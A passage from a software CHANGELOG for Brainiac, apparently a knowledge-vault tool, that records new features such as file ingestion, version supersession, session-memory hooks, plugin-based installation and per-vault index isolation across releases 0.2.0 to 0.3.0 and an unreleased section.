  bump command (rolls `[Unreleased]` into a dated section, keep-a-changelog).
  `tools/package_clients.py` now propagates the SSOT version into all three
  `plugin.json` at package time and `--validate-only` hard-fails on any
  version skew (pyproject vs plugin.json vs `SKILL_VERSION` vs `dist/COMPAT`).
  `/brainiac-update` gains a forced-clean-reinstall branch for installs
  predating this reconciliation (installed plugin version > marketplace
  version reads as a downgrade a normal `/plugin` update would refuse).

- **Brainiac parity build (ADR-0003, sessions s01–s13) — eight reference-vault
  capabilities ported kernel-generic, overlay-personalized:**
  1. **Binary ingestion** — `brain ingest` (+ `ingest-transcript`) drains
     `vault/inbox/` (a visible, gitignored drop zone; unknown extensions
     quarantine to `inbox/_quarantine/`) through the audited `write_note` path;
     originals archive immutably to `vault/raw/originals/`. Extraction deps
     join the default full-capacity install. Drains on every host `brain sync`
     plus the daily maintain floor.
  2. **Bitemporal versioning + supersession** — seven optional frontmatter
     keys (`document_date`, `effective_date`, `superseded_date`,
     `is_latest_version`, `superseded_by`, `previous_version`, `replaces`) and
     `brain supersede <old-id> <new-id>` (host-only, both sides of the chain
     via one audited write). `bases-query --latest-only` / `--as-of <date>`
     add temporal filtering, VM-allowed.
  3. **Typed entities + templates** — `type:` gains `person | company |
     project | meeting | decision | concept | daily`; kernel
     `templates/<type>.md` with `<vault>/overlay/templates/<type>.md`
     override; warn-only type-specific lint.
  4. **Session memory** (MEM-01/02) — `.brain/memory/` (`handoff.md`,
     `hot.md`, `lessons.md`, `archive/`), host-only, gitignored, never
     indexed; Claude Code CLI hooks inject/rotate it.
  5. **Richer brief/digest + scheduled curation/promotion** — HTML
     brief/digest renderers (pre-gated at an `Internal` ceiling, pure-render,
     written to `.brain/brief/`); the Sunday maintain branch now also runs
     `curate` (stale-link + PageRank revisit sample) and `promote-scan`; a
     daily recommendations-aging fold ports the reference organization's
     `recommendations-open.jsonl` schema. Date-gates are now due-since-last-run
     (`.brain/maintain-state.json`), not calendar-day-only, with a
     single-runner lock and per-branch crash safety.
  6. **Graphify discovery** — `src/brain/graphify.py` builds a real, bounded
     monthly link-discovery graph (`.brain/graph/graph.json`,
     `authoritative: false`, drift-gated, reuses existing embeddings, capped
     INFERRED edges); ADR-0003 Ruling 6/(a) supersedes the earlier
     "documented only" disposition.
  7. **Voice skill** (`.claude/skills/voice/`) — DRAFT/REWRITE/CHECK against
     the owner's overlay, zero hard-coded owner content, graceful degradation
     when an overlay category is missing.
  8. **Autoresearch cascade** (`.claude/skills/autoresearch/`) — on-invoke,
     bounded one-parameter-change retrieval self-tuning loop over
     `eval/harness_direct.py` + `eval/gate.py`'s non-inferiority gate; every
     run writes an `eval/runs/autoresearch-*.json` evidence artifact.

  All new host-broker verbs (`ingest`, `ingest-transcript`, `supersede`,
  `graphify`) are refused on `role=vm`; the VM_ALLOWED surface is unchanged.
  `routines/manifest.json`'s single-OS-task lock (host 1, VM 0) is untouched —
  every new cadence folds into the existing `brain-nightly` maintain branches.
  `voice` and `autoresearch` join the three-way skill packaging
  (`tools/package_clients.py`: 10 kernel+extras Cowork zips, up from 8).
  AGENTS.md §1/§2/§5/§6/§9 fold in the new tree entries, schema keys, verbs,
  and trust-table rows (ADR-0003 Appendix A).

- **Session memory + Claude Code CLI hooks (MEM-01/MEM-02, ADR-0003 Ruling 4):**
  `<vault>/.brain/memory/` (`handoff.md`, `hot.md`, `lessons.md`, `archive/`)
  is the host-only, gitignored, never-indexed session-memory contract —
  documented in `docs/session-memory.md` and AGENTS.md §9. `.claude/hooks/`
  ships `session-start.sh` (scaffolds + rotates the handoff, injects it as
  sanitized/fenced/labelled data, surfaces a stale-nightly warning),
  `pre-compact.sh` (checkpoint marker), and `block-vault-recursive-scan.py`
  (PreToolUse guard against recursive `find`/`grep` over the vault root),
  wired via `.claude/settings.json`. Ported from the reference vault's pinned
  reference (ADR-0003 Appendix B); auto-commit deliberately not ported (the
  audit chain already owns write provenance; commits stay human-owned).
- **Repo went public (2026-07-04):** `Autopsias/brainiac` is now public;
  `/plugin marketplace add Autopsias/brainiac` (GitHub form, no clone, no
  creds) and Cowork's Plugins-tab sync of the same repo were both verified
  live — see ADR-0002 addendum. Cowork's Plugins tab is now the primary
  skill-delivery path there, with Save-skill zips as fallback.
- **Plugin-first distribution**: install/update/uninstall docs now lead with
  the `brainiac-manager` Claude Code plugin (`/plugin marketplace add
  ~/brainiac` → `/plugin install brainiac-manager@profile-a-marketplace` →
  `/brainiac-install`), backed by four lifecycle skills (`/brainiac-install`,
  `/brainiac-update`, `/brainiac-cowork-setup`, `/brainiac-uninstall`). The
  old giant paste-into-your-AI prompt is kept only as the fallback for agents
  without plugin support (e.g. Codex). Cowork's skill delivery is
  unchanged and stays Save-skill `.skill` zips as primary — see
  `docs/adr/0002-cowork-plugin-skill-delivery.md`.

## [0.3.0] — 2026-07-04 (public tag `v1`)

- **Automatic per-vault index isolation**: `config.index_dir(vault)` now maps
  each resolved vault path to its own `vaults/<name>-<hash8>/` app-data
  subdir; `BrainCore` threads the vault into the index path and default audit
  log. N vaults coexist with no env var (`$BRAIN_INDEX_DIR` still overrides
  completely). Pre-0.3.0 global audit chains stay frozen at the legacy path
  with a one-time notice; the old global index is a dead cache (rebuild).
- **`install.sh`** one-command installer (private venv, PATH symlink, first
  index build) and **`docs/install/ai-install.md`** — a paste-into-your-AI
  prompt so non-terminal users can install via Claude Code / Codex / Cowork.
- **GitHub repo renamed** to `Autopsias/brainiac` (old URLs redirect); repo
  references updated. The pip package name stays `profile-a-brain` until the
  ADR-0001 clean-room export finalises public naming (trademark /
  name-availability check pending); the CLI command remains `brain`.

- **Default install is now full-capacity**: `pip install .` ships the
  direct-ONNX e5-small semantic embedder, sqlite-vec ANN backend, signed
  audit chain, PyYAML, and the ReDoS-guard regex engine — no extras to choose
  at install time. Constrained deployments strip with `pip install --no-deps .`
  (the code still degrades gracefully). The old capability extras remain as
  no-op aliases; `[mcp]`, `[embed]`, `[dev]`, `[eval]`, `[quant-tools]` stay
  truly optional.
- **Rebrand to Brainiac** (docs-level; repo/package slug unchanged until the
  clean-room export — see ADR 0001).
- README rewritten in plain language: first-time install, second-vault setup,
  a "For technical & security teams" section, harness-wiring summary.
- Doc fix: the live index + audit chain live in the per-user app-data dir
  (`config.index_dir()`), not `vault/.brain/` — README/AGENTS.md corrected.

## [0.2.0] — unreleased (internal)

- Pre-rename hardening state: `brain` CLI (search/get/recent/draft-capture +
  host-broker write, audit chain, sync/snapshot), sample vault, conventions
  validator.
- No public export has been cut yet — see ADR 0001 for the export mechanism
  that will produce `v1` when one is ready.
